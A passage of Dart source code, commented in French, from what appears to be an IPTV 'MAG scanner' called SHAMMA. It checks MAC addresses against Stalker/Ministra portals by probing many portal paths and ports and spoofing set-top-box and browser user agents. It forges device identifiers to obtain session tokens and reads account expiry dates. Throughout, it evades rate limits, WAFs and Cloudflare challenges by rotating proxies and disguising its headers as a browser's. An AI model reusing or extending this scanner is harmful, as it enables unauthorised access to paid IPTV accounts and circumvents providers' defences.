      '$base/stalker_portal/load.php',
      // Chemins supplémentaires (from proto v5.0.6)
      '$base/stalker_u.php',
      '$base/BoSSxxxx/portal.php',
      '$base/magaccess/portal.php',
      '$base/portalcc.php',
      '$base/bs.mag.portal.php',
      '$base/magportal/portal.php',
      '$base/maglove/portal.php',
      '$base/tek/server/load.php',
      '$base/emu/server/load.php',
      '$base/emu2/server/load.php',
      '$base/portalott.php',
      '$base/ghandi_portal/server/load.php',
      '$base/ghandi_portal/portal.php',
      '$base/lp/portal.php',
      '$base/magLoad.php',
      '$base/ministra/portal.php',
      '$base/portalstb/portal.php',
      '$base/portalmega.php',
      '$base/rmxportal/portal.php',
      '$base/powerfull/portal.php',
      '$base/korisnici/server/load.php',
      '$base/nettvmag/portal.php',
      '$base/cmdforex/portal.php',
      '$base/k/portal.php',
      '$base/p/portal.php',
      '$base/cp/server/load.php',
      '$base/extraportal.php',
      '$base/Link_Ok/portal.php',
      '$base/delko/portal.php',
      '$base/delko/server/load.php',
      '$base/bStream/portal.php',
      '$base/bStream/server/load.php',
      '$base/blowportal/portal.php',
      '$base/client/portal.php',
      '$base/server/move.php',
      '$base/xyc/server/load.php',
      // variante orthographique FR rencontrée sur certains serveurs
      '$base/serveur/load.php',
    ];

    // Si l'URL ne precise AUCUN port (donc port 80 par defaut), on tente
    // aussi les ports alternatifs les plus courants des portails FR/EU,
    // mais seulement APRES avoir essaye le port 80 (repli uniquement si 80
    // ne donne pas de token). On se limite aux 2 chemins les plus probables
    // par port pour ne pas exploser le nombre de requetes.
    final noExplicitPort = !parsed.hasPort && parsed.scheme == 'http';
    if (noExplicitPort) {
      const altPorts = [8080, 8000, 25461];
      final host = parsed.host;
      for (final port in altPorts) {
        final b = 'http://$host:$port';
        if (cleanPath.isNotEmpty) candidates.add('$b$cleanPath/portal.php');
        candidates.add('$b/c/portal.php');
        candidates.add('$b/portal.php');
      }
    }

    // Dédoublonne en gardant l'ordre
    final seen = <String>{};
    return candidates.where((c) => seen.add(c)).toList();
  }

  List<dynamic> _parseGenreList(dynamic data) {
    if (data is! Map) return [];
    final js = data['js'] ?? data;
    if (js is List) return js;
    if (js is Map) {
      for (final k in ['data', 'categories', 'results', 'items', 'list']) {
        if (js[k] is List) return js[k];
      }
    }
    return [];
  }

  List<String> _titlesFromList(List<dynamic> items) {
    final out = <String>[];
    for (final c in items) {
      if (c is! Map) continue;
      for (final f in ['title', 'category_name', 'name', 'genre_name', 'g_name']) {
        final v = (c[f] ?? '').toString().trim();
        if (v.isNotEmpty && v != 'null' && v != 'All' && v != '*') {
          out.add(v);
          break;
        }
      }
    }
    return out;
  }

  /// Convertit un timestamp Unix brut en DD/MM/YYYY pour l'affichage.
  String _normalizeExpiry(String raw) {
    final ts = int.tryParse(raw.split('(').first.trim());
    if (ts != null && ts > 946684800) {
      final dt = DateTime.fromMillisecondsSinceEpoch(ts * 1000);
      return '${dt.day.toString().padLeft(2,'0')}/${dt.month.toString().padLeft(2,'0')}/${dt.year}';
    }
    return raw;
  }

  String? _extractExpiryFromJs(dynamic js) {
    if (js is! Map) return null;
    for (final k in _expKeys) {
      final v = (js[k] ?? '').toString().trim();
      if (v.isNotEmpty && !_nullDates.contains(v)) return _normalizeExpiry(v);
    }
    for (final sub in ['data', 'account', 'user', 'info']) {
      final sd = js[sub];
      if (sd is Map) {
        for (final k in _expKeys) {
          final v = (sd[k] ?? '').toString().trim();
          if (v.isNotEmpty && !_nullDates.contains(v)) return _normalizeExpiry(v);
        }
      }
    }
    return null;
  }

  Future<String?> _deepExtractExpiration(String hostEndpoint, Map<String, String> headers, Map<String, String>? proxy, {String? token}) async {
    final tok = token ?? '';
    final endpoints = [
      '$hostEndpoint?type=account_info&action=get_main_info&JsHttpRequest=1-xml',
      if (tok.isNotEmpty) '$hostEndpoint?type=account_info&action=get_main_info&JsHttpRequest=1-xml&token=$tok',
      '$hostEndpoint?type=account_info&action=get_info&JsHttpRequest=1-xml',
      '$hostEndpoint?type=account_info&action=get_account_info&JsHttpRequest=1-xml',
      '$hostEndpoint?type=stb&action=get_profile&auth_second_step=1&hw_version_2=adece2bb1c34aa23affc14565c630e11f6e73ad1&JsHttpRequest=1-xml',
      '$hostEndpoint?type=stb&action=get_profile&hd=1&ver=218&JsHttpRequest=1-xml',
      '$hostEndpoint?type=account_info&action=get_main_info&phone=&JsHttpRequest=1-xml',
    ];
    for (final ep in endpoints) {
      try {
        // Meme transport curl que le handshake (ce serveur bloque Dio).
        final (body, st) = await _getWithCurl(ep, headers, proxy: proxy);
        if (st != 200 || body == null) continue;
        final text = body;
        try {
          final data = jsonDecode(body);
          final js = data is Map ? (data['js'] ?? data) : null;
          final v = _extractExpiryFromJs(js);
          if (v != null) return v;
        } catch (_) {}
        for (final k in _expKeys) {
          final m = RegExp('"$k"\\s*:\\s*"?([^",}\\]]+)"?').firstMatch(text);
          if (m != null) {
            final v = m.group(1)!.trim();
            if (v.isNotEmpty && !_nullDates.contains(v)) return _normalizeExpiry(v);
          }
        }
      } catch (_) {
        continue;
      }
    }
    return null;
  }

  bool _isExpiryPast(String expires) {
    final dt = _parseExpiryDate(expires);
    if (dt == null) return false;
    return dt.isBefore(DateTime.now());
  }

  static const _monthNames = {
    'january': 1, 'february': 2, 'march': 3, 'april': 4, 'may': 5, 'june': 6,
    'july': 7, 'august': 8, 'september': 9, 'october': 10, 'november': 11, 'december': 12,
    'jan': 1, 'feb': 2, 'mar': 3, 'apr': 4, 'jun': 6, 'jul': 7, 'aug': 8,
    'sep': 9, 'oct': 10, 'nov': 11, 'dec': 12,
  };

  DateTime? _parseExpiryDate(String raw) {
    final s = raw.split('(').first.trim();
    final ts = int.tryParse(s);
    if (ts != null && ts > 1000000000) {
      // > ~2001 en secondes. Certains portails renvoient déjà des
      // millisecondes (≥ 1e12) : ne pas re-multiplier par 1000, sinon on
      // obtient l'année ~55000 (jamais « expiré »). On détecte l'unité.
      final ms = ts >= 1000000000000 ? ts : ts * 1000;
      return DateTime.fromMillisecondsSinceEpoch(ms);
    }
    // YYYY-MM-DD  ou  YYYY-MM-DD HH:MM:SS
    final iso = RegExp(r'^(\d{4})-(\d{2})-(\d{2})').firstMatch(s);
    if (iso != null) {
      try { return DateTime(int.parse(iso.group(1)!), int.parse(iso.group(2)!), int.parse(iso.group(3)!)); } catch (_) {}
    }
    // DD/MM/YYYY
    final dmy = RegExp(r'^(\d{2})/(\d{2})/(\d{4})').firstMatch(s);
    if (dmy != null) {
      try { return DateTime(int.parse(dmy.group(3)!), int.parse(dmy.group(2)!), int.parse(dmy.group(1)!)); } catch (_) {}
    }
    // DD.MM.YYYY
    final dot = RegExp(r'^(\d{1,2})\.(\d{1,2})\.(\d{4})').firstMatch(s);
    if (dot != null) {
      try { return DateTime(int.parse(dot.group(3)!), int.parse(dot.group(2)!), int.parse(dot.group(1)!)); } catch (_) {}
    }
    // "May 10, 2026" ou "May 10, 2026, 10:06 pm"
    final eng = RegExp(r'([A-Za-z]+)\s+(\d{1,2}),?\s+(\d{4})').firstMatch(s);
    if (eng != null) {
      final m = _monthNames[eng.group(1)!.toLowerCase()];
      final d = int.tryParse(eng.group(2)!);
      final y = int.tryParse(eng.group(3)!);
      if (m != null && d != null && y != null) {
        try { return DateTime(y, m, d); } catch (_) {}
      }
    }
    return null;
  }

  // --- MAG SCANNER : TEST DE MULTIPLES MÉTHODES (UA + Modèle MAG + Curl) ---
  Future<Map<String, dynamic>> _checkMac(String server, String mac, Map<String, String>? proxy, {String? portalEndpoint, String? forcedUaName}) async {
    // Tout passe par flutter_curl (handshake ET post-token) : beaucoup de
    // portails bloquent l'empreinte TLS de Dio, ce qui faisait echouer le
    // account_info apres un token pourtant valide (0 hit sur des MACs valides).
    // Préserve le CASING du MAC entrant : certains portails (ex. Masterlocal)
    // n'acceptent le MAC que dans un casing précis (min OU MAJ, pas l'autre).
    // Le SN/signature calculés par _generateIds, eux, restent toujours en MAJ
    // (standard MAG : _generateIds fait son propre toUpperCase en interne).
    final macDecode = Uri.decodeComponent(mac).replaceAll('-', ':');

    if (!_isValidStalkerMac(macDecode)) {
      return {'valid': false, 'reason': 'MAC non-Stalker', 'responseCode': 'FAIL'};
    }

    final ids = _generateIds(macDecode);
    final portal = _normalizeMagPortal(server);
    var hostEndpoint = portal['hostEndpoint']!;
    final portalBase = portal['portalBase']!;
    final serv = portal['serv']!;

    // Cooldown adaptatif : attend si ce portail a renvoyé 429 récemment
    if (proxy == null) await _waitCooldown(portalBase);

    // Si un endpoint est forcé manuellement, ne tester que celui-là
    final endpoints = portalEndpoint != null
        ? ['$portalBase$portalEndpoint']
        : _magEndpointCandidates(server);
    print('[SHAMMA] MAG $macDecode : ${endpoints.length} chemins a tester -> $endpoints');

    String? token;
    String? successMethod;
    String? successModel;
    String cfBrowserUa = ''; // UA navigateur gagnant si handshake CF/Safari
    int _lastHandshakeCode = 0; // dernier code HTTP reçu (pour remplacer "NO TOKEN")
    // Un HTTP 200 SANS token dont le corps n'est pas du JSON Stalker (HTML,
    // challenge Cloudflare servi en 200, page du proxy...) : le front répond OK
    // mais sert une page de défi au lieu du handshake. Dans ce cas on force la
    // phase CF/Safari (UA navigateur) comme pour un 403/302.
    bool challenge200 = false;
    String challengeKind = ''; // 'js' | 'managed' | 'html' (type du challenge 200)
    String cfOriginError = ''; // code erreur CF origine/DNS (1000, 521...) si détecté

    final allMethods = [
      {'name': 'MAG200', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 2 rev: 250 Safari/533.3', 'model': 'MAG200'},
      {'name': 'MAG250', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250 stbapp ver: 4 rev: 1612 Mobile Safari/533.3', 'model': 'MAG250'},
      {'name': 'MAG250r250', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250 stbapp ver: 2 rev: 250 Safari/533.3', 'model': 'MAG250'},
      {'name': 'MAG254', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254 stbapp ver: 4 rev: 1412 Mobile Safari/533.3', 'model': 'MAG254'},
      {'name': 'MAG270', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG270 stbapp ver: 2 rev: 250 Safari/533.3', 'model': 'MAG270'},
      {'name': 'MAG322', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG322 stbapp ver: 4 rev: 1721 Mobile Safari/533.3', 'model': 'MAG322'},
      {'name': 'MAG349', 'ua': 'Mozilla/5.0 (Linux; Android 9; MAG349) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36', 'model': 'MAG349'},
      {'name': 'CF/Safari', 'ua': 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.1 Safari/605.1.15', 'model': 'MAG250'},
      {'name': 'Chr.45', 'ua': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.101 Safari/537.36', 'model': 'MAG250'},
      {'name': 'Chr.120', 'ua': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36', 'model': 'MAG250'},
      {'name': 'VLC', 'ua': 'VLC/3.0.21 LibVLC/3.0.21', 'model': 'MAG250'},
      {'name': 'Formuler', 'ua': 'Mozilla/5.0 (Linux; Android 9; Formuler Z10 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36', 'model': 'Formuler Z10 Pro'},
      {'name': 'Tizen4', 'ua': 'Mozilla/5.0 (SMART-TV; Linux; Tizen 4.0) AppleWebKit/538.1 (KHTML, like Gecko) Version/4.0 TV Safari/538.1', 'model': 'Samsung Tizen 4'},
      {'name': 'Tizen5', 'ua': 'Mozilla/5.0 (SMART-TV; Linux; Tizen 5.0) AppleWebKit/538.1 (KHTML, like Gecko) Version/5.0 TV Safari/538.1', 'model': 'Samsung Tizen 5'},
      // ── Ajoutés v6.6.54 pour matcher les chips de server_type_screen ────
      {'name': 'MAG256', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG256 stbapp ver: 4 rev: 2729 Mobile Safari/533.3', 'model': 'MAG256'},
      {'name': 'MAG324', 'ua': 'Mozilla/5.0 (Linux; Android 11; MAG324) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36', 'model': 'MAG324'},
      {'name': 'MAG351', 'ua': 'Mozilla/5.0 (Linux; Android 11; MAG351) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Mobile Safari/537.36', 'model': 'MAG351'},
      {'name': 'MAG250r200', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 4 rev: 1812 Safari/533.3', 'model': 'MAG250'},
      {'name': 'MAG254r200', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 4 rev: 1612 Safari/533.3', 'model': 'MAG254'},
      {'name': 'MAG250s', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250 stbapp ver: 4 rev: 1812 Safari/533.3', 'model': 'MAG250'},
      {'name': 'MAG254s', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG254 stbapp ver: 4 rev: 1812 Safari/533.3', 'model': 'MAG254'},
      {'name': 'MAG322s', 'ua': 'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG322 stbapp ver: 4 rev: 1812 Safari/533.3', 'model': 'MAG322'},
      {'name': 'Tizen6', 'ua': 'Mozilla/5.0 (SMART-TV; Linux; Tizen 6.0) AppleWebKit/538.1 (KHTML, like Gecko) Version/6.0 TV Safari/538.1', 'model': 'Samsung Tizen 6'},
      {'name': 'WebOS4', 'ua': 'Mozilla/5.0 (Web0S; Linux/SmartTV) AppleWebKit/538.2 (KHTML, like Gecko) Large Screen WebAppManager Safari/538.2', 'model': 'LG WebOS 4'},
      {'name': 'WebOS5', 'ua': 'Mozilla/5.0 (Web0S; Linux/SmartTV) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1 Safari/605.1.15 WebAppManager', 'model': 'LG WebOS 5'},
      {'name': 'AndroidTV', 'ua': 'Mozilla/5.0 (Linux; Android 11; AndroidTV Box) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.106 Safari/537.36', 'model': 'AndroidTV'},
    ];
    // Si un UA est forcé, on ne teste que celui-là (scan plus rapide)
    // Sinon, si un UA a été validé par le test source pour ce serveur → le mettre en tête
    List<Map<String, String>> methods;
    if (forcedUaName != null) {
      methods = allMethods.where((m) => m['name'] == forcedUaName).toList();
      // Garde-fou : si le nom forcé n'existe pas dans allMethods, on retombe
      // sur la liste complète plutôt que de laisser un .first planter plus loin
      // avec "Bad state: No element" (bug vu avec Tizen5 avant qu'il soit ajouté).
      if (methods.isEmpty) methods = allMethods;
    } else {
      final savedUaName = _bestUaByServer[portal['serv']!];
      if (savedUaName != null) {
        final preferred = allMethods.where((m) => m['name'] == savedUaName).toList();
        final rest = allMethods.where((m) => m['name'] != savedUaName).toList();
        methods = [...preferred, ...rest];
      } else {
        methods = allMethods;
      }
    }

    // ── Phase 1 : batch parallèle sur les N premiers endpoints ─────────────
    // Les 5 chemins les plus courants (~90 % des serveurs réels) sont testés
    // simultanément avec le premier UA de la liste pour trouver le bon chemin
    // en un seul aller-réseau. Si l'un répond avec un token, on arrête.
    // En mode proxy : IP distinctes → tester plus d'endpoints en parallèle ne coûte rien.
    final batchSize = (portalEndpoint != null) ? 1 : (proxy != null ? 7 : 3);
    final batchEndpoints = endpoints.take(batchSize).toList();
    final firstMethod = methods.first;

    if (token == null) {
      final batchResults = await Future.wait(
        batchEndpoints.map((ep) async {
          final url = '$ep?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
          final hdrs = _getMagHeaders(ep, serv, firstMethod['ua']!, macDecode, ids['adid']!, '');
          try {
            final (body, statusCode, cookieToken, retryAfterSec) = await _handshakeGet(url, hdrs, proxy: proxy);
            print('[SHAMMA] [batch] handshake ${firstMethod['name']} @ $ep -> $statusCode');
            if (statusCode == 200 && body != null && !_isDebugDumpResponse(body)) {
              String? t;
              try { t = jsonDecode(body)['js']?['token']?.toString(); } catch (_) {
                t = _extractTokenFromBody(body);
              }
              t ??= cookieToken; // fallback: token depuis Set-Cookie header
              if (t != null && t != 'null' && t.isNotEmpty) {
                return {'endpoint': ep, 'token': t, 'method': firstMethod['name'], 'model': firstMethod['model']};
              }
              // 200 sans token : challenge éventuel (HTML/Cloudflare servi en 200).
              if (_isChallenge200(body)) {
                return {'endpoint': ep, 'status': statusCode, 'retryAfter': retryAfterSec,
                        'challenge': true, 'challengeKind': _challengeLabel(body)};
              }
            }
            // Erreur Cloudflare origine/DNS (1000, 521...) sur ce chemin.
            final cfErr = _cfOriginErrorCode(body);
            return {'endpoint': ep, 'status': statusCode, 'retryAfter': retryAfterSec,
                    if (cfErr.isNotEmpty) 'cfOrigin': cfErr};
          } catch (_) {
            return {'endpoint': ep, 'status': -1};
          }
        }),
      );

      bool batch429 = false;
      int? batchRetryAfter;
      for (final r in batchResults) {
        if (r['token'] != null) {
          token = r['token'] as String;
          hostEndpoint = r['endpoint'] as String;
          successMethod = r['method'] as String;
          successModel = r['model'] as String;
          print('[SHAMMA] TOKEN OK [batch] via $successMethod @ $hostEndpoint');
          break;
        }
        final sc = r['status'] as int? ?? 0;
        if (sc > 0) _lastHandshakeCode = sc;
        if (r['challenge'] == true) {
          challenge200 = true;
          challengeKind = (r['challengeKind'] ?? 'html').toString();
        }
        if (r['cfOrigin'] != null && cfOriginError.isEmpty) {
          cfOriginError = r['cfOrigin'].toString();
        }
        if (sc == 429 || sc == 503) batch429 = true;
        final ra = r['retryAfter'] as int?;
        if (ra != null && (batchRetryAfter == null || ra > batchRetryAfter)) batchRetryAfter = ra;
      }
      // Serveur rate-limit → noter le cooldown et arrêter ce MAC
      if (token == null && batch429) {
        if (proxy == null) _note429(portalBase, retryAfterSec: batchRetryAfter);
        return {'valid': false, 'reason': 'Rate-limit (HTTP 429/503)', 'responseCode': 'BAN_IP'};
      }
    }

    // ── Phase 2 : séquentiel sur les endpoints restants × tous les UA ───────
    // Seulement si le batch n'a pas trouvé de token.
    final remainingEndpoints = token != null ? <String>[] : endpoints.skip(batchSize).toList();
    // Réessayer aussi les endpoints du batch avec les UA alternatifs si échec
    final phase2Endpoints = token != null
        ? <String>[]
        : [...batchEndpoints, ...remainingEndpoints];

    for (final endpoint in phase2Endpoints) {
      // Sauter le premier UA sur les batchEndpoints (déjà testé en phase 1)
      final startIdx = batchEndpoints.contains(endpoint) ? 1 : 0;
      final methodsToTry = methods.skip(startIdx).toList();

      for (final method in methodsToTry) {
        final handshakeUrl = '$endpoint?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
        final handshakeHeaders = _getMagHeaders(endpoint, serv, method['ua']!, macDecode, ids['adid']!, '');

        try {
          final (body, statusCode, cookieToken, retryAfterSec) = await _handshakeGet(handshakeUrl, handshakeHeaders, proxy: proxy);
          print('[SHAMMA] handshake ${method['name']} @ $endpoint -> status $statusCode');
          if ((statusCode ?? 0) > 0) _lastHandshakeCode = statusCode!;

          if (statusCode == 404) break;
          if (statusCode == 429 || statusCode == 503) {
            if (proxy == null) _note429(portalBase, retryAfterSec: retryAfterSec);
            break;
          }
          // 430 = code non standard de throttle/anti-bot (le serveur nous freine,
          // ou en-têtes trop gros). On le traite comme un rate-limit : back-off
          // serveur + on sort, SANS le mettre en _banCodes → le code reste visible
          // "430" et le proxy est mis en cooldown (pas récompensé) côté dashboard.
          if (statusCode == 430) {
            if (proxy == null) _note429(portalBase, retryAfterSec: retryAfterSec);
            break;
          }
          // Erreur Cloudflare origine/DNS (1000 "DNS prohibited IP", 521...) :
          // le front refuse de router vers l'origine. Rien à franchir, c'est le
          // serveur/nom d'hôte qui est mort → on note le code et on sort.
          final cfErr = _cfOriginErrorCode(body);
          if (cfErr.isNotEmpty) {
            if (cfOriginError.isEmpty) cfOriginError = cfErr;
            print('[SHAMMA] erreur Cloudflare origine $cfErr @ $endpoint (serveur injoignable)');
            break;
          }
          // Détection WAF (PROXY-V8-PRO, Cloudflare challenge, etc.)
          // Signature : 403 + body avec marqueur connu → l'IP/proxy est brûlée.
          if (statusCode == 403 && body != null) {
            final low = body.toLowerCase();
            if (low.contains('proxy-v8-pro') ||
                low.contains('cf-mitigated') ||
                low.contains('cf-chl') ||
                low.contains('cloudflare') && low.contains('attention required') ||
                low.contains('access denied') ||
                (low.contains('403 forbidden') && low.contains('localhost.localdomain'))) {
              _wafHits[portalBase] = (_wafHits[portalBase] ?? 0) + 1;
              print('[SHAMMA] WAF détecté sur $portalBase (count=${_wafHits[portalBase]})');
            }
            break;
          }

          if (statusCode == 200 && body != null && !_isDebugDumpResponse(body)) {
            try {
              final data = jsonDecode(body);
              token = data['js']?['token']?.toString();
            } catch (_) {
              token = _extractTokenFromBody(body);
            }
            token ??= cookieToken; // fallback: token depuis Set-Cookie header

            if (token != null && token != 'null' && token.isNotEmpty) {
              hostEndpoint = endpoint;
              successMethod = method['name'];
              successModel = method['model'];
              if (proxy == null) _resetCooldown(portalBase);
              print('[SHAMMA] TOKEN OK via ${method['name']} @ $endpoint');
              break;
            }
            // 200 mais pas de token : si le corps est une page de challenge
            // (HTML/Cloudflare servi en 200), on force la phase CF/Safari.
            if (_isChallenge200(body)) {
              challenge200 = true;
              challengeKind = _challengeLabel(body);
              print('[SHAMMA] 200 sans token = challenge[$challengeKind] @ $endpoint -> CF/Safari forcé');
            }
          } else if (statusCode == 200 && body != null && _isDebugDumpResponse(body)) {
            print('[SHAMMA] FAKE handshake (debug dump) @ $endpoint — ignoré');
            // Blacklist immédiate du proxy coupable : il pollue tout le scan
            final badProxy = proxy?['http'];
            if (badProxy != null && badProxy.isNotEmpty) {
              ProxyManager.shared?.reportFakeResponse(badProxy);
              print('[SHAMMA] proxy $badProxy blacklisté (debug dump systématique)');
            }
          }
        } catch (_) {
          break;
        }
      }
      if (token != null && token != 'null' && token.isNotEmpty) break;
      // Sortir aussi si le serveur rate-limite (eviter le pilonnage)
      if (_lastHandshakeCode == 429 || _lastHandshakeCode == 503 || _lastHandshakeCode == 430) break;
    }

    // ── Phase 2.5 : stratégie CF/Safari (bypass Cloudflare par UA navigateur) ─
    // Déclenchée quand Cloudflare a été détecté (403 + marqueurs CF), sur un
    // 403 générique, OU sur une REDIRECTION 301/302/307/308 au handshake :
    // beaucoup de fronts Cloudflare renvoient un 302 vers leur challenge quand
    // ils voient le fingerprint STB, mais servent directement le portail en 200
    // à un vrai UA navigateur avec en-têtes complets. On rejoue donc le
    // handshake Stalker avec UA + en-têtes navigateur. Si ça passe, tout le
    // reste de la session (get_profile, account_info, contenu) réutilisera ces
    // en-têtes (voir cfBrowserUa plus bas) — sinon CF rebloquerait aussitôt.
    const _cfRedirectCodes = {301, 302, 307, 308};
    if (cfSafariFallback && (token == null || token == 'null') &&
        cfOriginError.isEmpty && // origine CF morte (1000...) : inutile d'insister
        _lastHandshakeCode != 429 && _lastHandshakeCode != 503 && _lastHandshakeCode != 430 &&
        ((_wafHits[portalBase] ?? 0) > 0 || _lastHandshakeCode == 403 ||
         challenge200 ||
         _cfRedirectCodes.contains(_lastHandshakeCode))) {
      // Liste d'essais aplatie : le couple (endpoint, UA) gagnant déjà mémorisé
      // pour ce serveur D'ABORD, puis la recherche complète en repli.
      final cached = _cfSafariWinner[portalBase];
      final attempts = <(String, String)>[
        if (cached != null) cached,
        for (final endpoint in endpoints.take(5))
          for (final bUa in _browserUserAgents) (endpoint, bUa),
      ];
      for (final (endpoint, bUa) in attempts) {
        final hsUrl = '$endpoint?type=stb&action=handshake&token=&prehash=0&JsHttpRequest=1-xml';
        final hdrs = _browserizeHeaders(
            _getMagHeaders(endpoint, serv, bUa, macDecode, ids['adid']!, ''), bUa);
        try {
          final (body, sc, cookieToken, retryAfterSecCf) = await _handshakeGet(hsUrl, hdrs, proxy: proxy);
          print('[SHAMMA] [CF/Safari] handshake @ $endpoint -> $sc');
          if (sc != null && sc > 0) _lastHandshakeCode = sc;
          if (sc == 200 && body != null && !_isDebugDumpResponse(body)) {
            String? t;
            try { t = jsonDecode(body)['js']?['token']?.toString(); } catch (_) {
              t = _extractTokenFromBody(body);
            }
            t ??= cookieToken; // token depuis Set-Cookie
            if (t != null && t != 'null' && t.isNotEmpty) {
              token = t;
              hostEndpoint = endpoint;
              successMethod = 'CF/Safari';
              successModel = successModel ?? 'MAG250';
              cfBrowserUa = bUa;
              _cfSafariWinner[portalBase] = (endpoint, bUa); // mémorise le gagnant
              print('[SHAMMA] TOKEN OK [CF/Safari] @ $endpoint');
              break;
            }
          }
          if (sc == 429 || sc == 503 || sc == 430) { if (proxy == null) _note429(portalBase, retryAfterSec: retryAfterSecCf); break; }
        } catch (_) {}
      }
    }

    // ── Phase 3 : fallback prehash=262 (certains portails stricts) ───────────
    // Seulement si phases 1+2 ont échoué ET que le serveur n'a pas rate-limité.
    if ((token == null || token == 'null') &&
        _lastHandshakeCode != 429 && _lastHandshakeCode != 503 && _lastHandshakeCode != 430 &&
        !_banCodes.contains(_lastHandshakeCode)) {
      final ph262Endpoints = endpoints.take(5).toList();
      for (final endpoint in ph262Endpoints) {
        final random262 = ids['adid']!.substring(0, 8);
        final hsUrl262 = '$endpoint?type=stb&action=handshake&JsHttpRequest=1-xml&prehash=262&token=&random=$random262';
        final hdrs262 = _getMagHeaders(endpoint, serv, methods.first['ua']!, macDecode, ids['adid']!, '');
        try {
          final (body, sc, cookieToken, retryAfterSec262) = await _handshakeGet(hsUrl262, hdrs262, proxy: proxy);
          print('[SHAMMA] [ph=262] handshake @ $endpoint -> $sc');
          if (sc != null && sc > 0) _lastHandshakeCode = sc;
          if (sc == 200 && body != null && !_isDebugDumpResponse(body)) {
            String? t;
            try { t = jsonDecode(body)['js']?['token']?.toString(); } catch (_) {
              t = _extractTokenFromBody(body);
            }
            t ??= cookieToken; // fallback: token depuis Set-Cookie header
            if (t != null && t != 'null' && t.isNotEmpty) {
              token = t;
              hostEndpoint = endpoint;
              successMethod = 'MAG[ph=262]';
              successModel = methods.first['model']!;
              print('[SHAMMA] TOKEN OK [ph=262] @ $endpoint');
              break;
            }
          }
          if (sc == 429 || sc == 503) { if (proxy == null) _note429(portalBase, retryAfterSec: retryAfterSec262); break; }
        } catch (_) {}
      }
    }

    // ── Phase 4 : fallback handshake &sn= (vieux panels Stalker) ─────────────
    // Certains panneaux anciens n'acceptent le handshake que via numéro de série.
    if ((token == null || token == 'null') &&
        _lastHandshakeCode != 429 && _lastHandshakeCode != 503 && _lastHandshakeCode != 430 &&
        !_banCodes.contains(_lastHandshakeCode)) {
      final snFull = ids['sn_cut']!;
      for (final endpoint in endpoints.take(3)) {
        final hsSnUrl = '$endpoint?type=stb&action=handshake&sn=$snFull&JsHttpRequest=1-xml';
        final hdrs = _getMagHeaders(endpoint, serv, methods.first['ua']!, macDecode, ids['adid']!, '');
        try {
          final (body, sc, cookieToken, retryAfterSec4) = await _handshakeGet(hsSnUrl, hdrs, proxy: proxy);
          print('[SHAMMA] [sn=] handshake @ $endpoint -> $sc');
          if (sc != null && sc > 0) _lastHandshakeCode = sc;
          if (sc == 200 && body != null && !_isDebugDumpResponse(body)) {
            String? t;
            try { t = jsonDecode(body)['js']?['token']?.toString(); } catch (_) {
              t = _extractTokenFromBody(body);
            }
            t ??= cookieToken;
            if (t != null && t != 'null' && t.isNotEmpty) {
              token = t;
              hostEndpoint = endpoint;
              successMethod = 'MAG[sn=]';
              successModel = methods.first['model']!;
              print('[SHAMMA] TOKEN OK [sn=] @ $endpoint');
              break;
            }
          }
          if (sc == 429 || sc == 503) { if (proxy == null) _note429(portalBase, retryAfterSec: retryAfterSec4); break; }
        } catch (_) {}
      }
    }

    if (token == null || token == 'null' || successMethod == null || successModel == null) {
      print('[SHAMMA] AUCUN TOKEN pour $macDecode (tous les chemins ont echoue)');
      // Erreur Cloudflare origine/DNS (1000, 521...) : le serveur est injoignable
      // par ce nom d'hôte. Ce N'EST PAS la faute du proxy → on ne le brûle PAS
      // (pas de _noteBanIp) et on affiche un code clair plutôt que "BAN_IP".
      if (cfOriginError.isNotEmpty) {
        final human = cfOriginError == '1000'
            ? '1000 — DNS pointe vers une IP interdite (serveur mort par ce nom)'
            : (cfOriginError.startsWith('52')
                ? '$cfOriginError — origine Cloudflare injoignable'
                : '$cfOriginError — erreur Cloudflare origine');
        return {
          'valid': false,
          'reason': 'Cloudflare $human — essaie l\'IP d\'origine réelle:port',
          'responseCode': 'CF-$cfOriginError',
          'cf_origin_error': cfOriginError,
        };
      }
      // WAF détecté (PROXY-V8-PRO, Cloudflare) → proxy brûlé sur ce serveur
      if ((_wafHits[portalBase] ?? 0) > 0) {
        return {'valid': false, 'reason': 'WAF (proxy/IP brûlée)', 'responseCode': 'WAF', 'waf': true};
